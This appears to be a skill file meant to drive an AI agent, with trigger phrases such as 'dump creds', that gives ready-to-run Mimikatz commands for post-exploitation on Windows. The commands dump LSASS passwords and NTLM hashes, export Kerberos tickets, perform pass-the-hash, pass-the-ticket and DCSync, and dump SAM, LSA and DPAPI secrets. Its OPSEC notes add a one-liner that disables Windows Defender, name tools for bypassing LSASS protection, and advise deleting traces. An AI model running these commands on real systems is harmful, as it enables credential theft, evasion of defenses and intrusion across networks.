---
name: "mimikatz-dump"
description: "Extract plaintext passwords, NTLM hashes, Kerberos tickets, and secrets from Windows LSASS using Mimikatz."
tags: ["red-team", "credential-extraction", "windows", "post-exploitation"]
---
# mimikatz-dump
In-memory credential extraction tool for Windows — dumps plaintext creds, NTLM hashes, Kerberos tickets, and DPAPI secrets from LSASS.

## When to use
- "Dump creds" / "get hashes" / "pass the hash" / "extract tickets"
- Post-exploitation credential harvesting on compromised Windows host
- Lateral movement via Pass-the-Hash or Pass-the-Ticket
- NTLM hash extraction for offline cracking
- Kerberoasting ticket collection

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\mimikatz\x64\mimikatz.exe`
- **REQUIRES: SYSTEM or local Administrator privileges**
- **⚠️ HIGH AV DETECTION RISK** — flagged by virtually every AV/EDR
- Bypass options: obfuscated builds, LSASS dump + offline parsing, Invoke-Mimikatz in memory
- Windows Defender must be disabled or bypassed
- SeDebugPrivilege required (auto-enabled with `privilege::debug`)

## Core commands

```powershell
# Set binary path
$mimi = "D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\mimikatz\x64\mimikatz.exe"

# Interactive session — launch and run commands
& $mimi

# One-liner: dump all logon passwords (most common use)
& $mimi "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Dump NTLM hashes only
& $mimi "privilege::debug" "sekurlsa::msv" "exit"

# Extract Kerberos tickets (TGTs/TGSs)
& $mimi "privilege::debug" "sekurlsa::tickets /export" "exit"
# Tickets saved as .kirbi files in current directory

# Pass-the-Hash (spawn process with stolen hash)
& $mimi "privilege::debug" "sekurlsa::pth /user:Administrator /domain:CORP /ntlm:HASH_HERE /run:cmd.exe" "exit"

# Pass-the-Ticket (inject Kerberos ticket)
& $mimi "kerberos::ptt ticket.kirbi" "exit"

# DCSync — dump domain hashes without touching LSASS (requires DA privs)
& $mimi "lsadump::dcsync /domain:corp.local /all /csv" "exit"
& $mimi "lsadump::dcsync /domain:corp.local /user:Administrator" "exit"

# SAM database dump (local accounts)
& $mimi "privilege::debug" "token::elevate" "lsadump::sam" "exit"

# LSA secrets (service account creds, cached domain creds)
& $mimi "privilege::debug" "token::elevate" "lsadump::secrets" "exit"

# DPAPI — decrypt browser/credential manager secrets
& $mimi "privilege::debug" "dpapi::cred /in:C:\Users\user\AppData\Local\Microsoft\Credentials\CREDFILE" "exit"

# Dump LSASS to file for offline parsing (stealthier)
# Step 1: Create minidump (no mimikatz needed for this step)
# Using ProcDump: procdump.exe -accepteula -ma lsass.exe C:\temp\lsass.dmp
# Step 2: Parse offline
& $mimi "sekurlsa::minidump C:\temp\lsass.dmp" "sekurlsa::logonpasswords" "exit"

# Log output to file
& $mimi "privilege::debug" "sekurlsa::logonpasswords" "exit" | Out-File C:\temp\mimikatz_out.txt
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\Credential_Extraction\mimikatz\x64\`

## OPSEC notes
- **Mimikatz.exe on disk = instant AV flag on most modern endpoints**
- Prefer: in-memory execution (Invoke-Mimikatz), or LSASS dump → offline parse
- `sekurlsa::logonpasswords` reads LSASS memory — may trigger Credential Guard alerts
- DCSync is louder than LSASS dump — generates DC replication events (Event 4662)
- Disable Windows Defender before running: `Set-MpPreference -DisableRealtimeMonitoring $true`
- Consider PPLKiller or mimidrv.sys for Protected Process Light bypass
- Credential Guard (Win10+) prevents WDigest plaintext — only NTLM hashes available
- Clean up: delete exported .kirbi files and output logs after use

## Keychain keys needed
- None

## Related skills
- lazagne-extract
- impacket-suite
- bloodhound-ad
- hashcat-crack
